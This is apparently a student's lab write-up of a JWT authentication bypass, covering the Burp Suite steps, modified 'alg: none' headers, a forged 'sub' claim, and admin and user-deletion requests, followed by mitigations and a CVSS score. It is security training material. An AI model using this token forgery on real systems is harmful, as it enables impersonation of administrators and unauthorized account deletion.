# JWT Authentication Bypass via Flawed Signature Verification

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image-1.png)


## Description

The application uses JSON Web Tokens (JWTs) for session management. However, the JWT implementation is insecurely configured to accept unsigned tokens.

The server trusts JWT claims even when the token's signature is removed and the algorithm is changed to `none`. This allows an attacker to modify security-sensitive claims and impersonate other users without possessing the signing key.

In this lab, the vulnerability is exploited by changing the `sub` claim from a normal user account to `administrator`, setting the JWT algorithm to `none`, removing the signature, and accessing the administrative interface.

---

## Steps to Exploit

1. Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

2. Intercept an authenticated request using Burp Suite.
3. Locate the session cookie containing a JWT.
4. Send the request to Burp Repeater.
5. Change the request path to:

```text
/ admin
```

6. Decode the JWT and inspect its claims.
7. Locate the `sub` claim.

### Original Payload

```json
{
  "sub": "wiener"
}
```

8. Modify the value to:

```json
{
  "sub": "administrator"
}
```

9. Decode the JWT header and locate the `alg` parameter.

### Original Header

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

10. Modify the header to:

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

11. Apply the changes.
12. Remove the JWT signature completely while retaining the trailing dot after the payload.
13. Send the modified request.
14. Observe that the administrative panel becomes accessible.
15. Locate the user deletion functionality.
16. Send a request to delete the target account.
17. The lab is solved successfully.

---

## Proof of Concept

### Original JWT Header

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

### Modified JWT Header

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

### Original JWT Payload

```json
{
  "sub": "wiener"
}
```

### Modified JWT Payload

```json
{
  "sub": "administrator"
}
```

### Administrative Request

```http
GET /admin HTTP/1.1
Cookie: session=<modified-jwt>
```

### Administrative Action

```http
GET /admin/delete?username=carlos HTTP/1.1
Cookie: session=<modified-jwt>
```

### Result

```text
Administrative access granted.
Target user deleted successfully.
```

The server accepts the unsigned JWT and grants administrator privileges.

---

## Impact

- Authentication bypass.
- Privilege escalation to administrator accounts.
- Unauthorized access to restricted functionality.
- Ability to perform administrative actions.
- Potential compromise of all user accounts.
- Complete breakdown of JWT-based authentication controls.

---

## Mitigation / Remediation

1. Never allow the `none` algorithm in production environments.
2. Always verify JWT signatures before processing claims.
3. Reject unsigned JWTs.
4. Explicitly enforce approved signing algorithms.
5. Validate issuer, audience, and expiration claims.
6. Store signing keys securely and rotate them regularly.
7. Conduct periodic security reviews of JWT implementations.

---

## CVSS Score

**CVSS v3.1 Score: 9.1 (Critical)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple token manipulation)

**Privileges Required:** Low (Requires access to a standard user account)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Access to sensitive administrative data)

**Integrity Impact:** High (Ability to perform privileged actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to JWT authentication bypass because it accepts unsigned tokens when the algorithm is set to `none`. An attacker can modify JWT claims and impersonate privileged users without possessing the signing key. Proper signature verification and strict algorithm enforcement are essential to prevent this class of vulnerability.
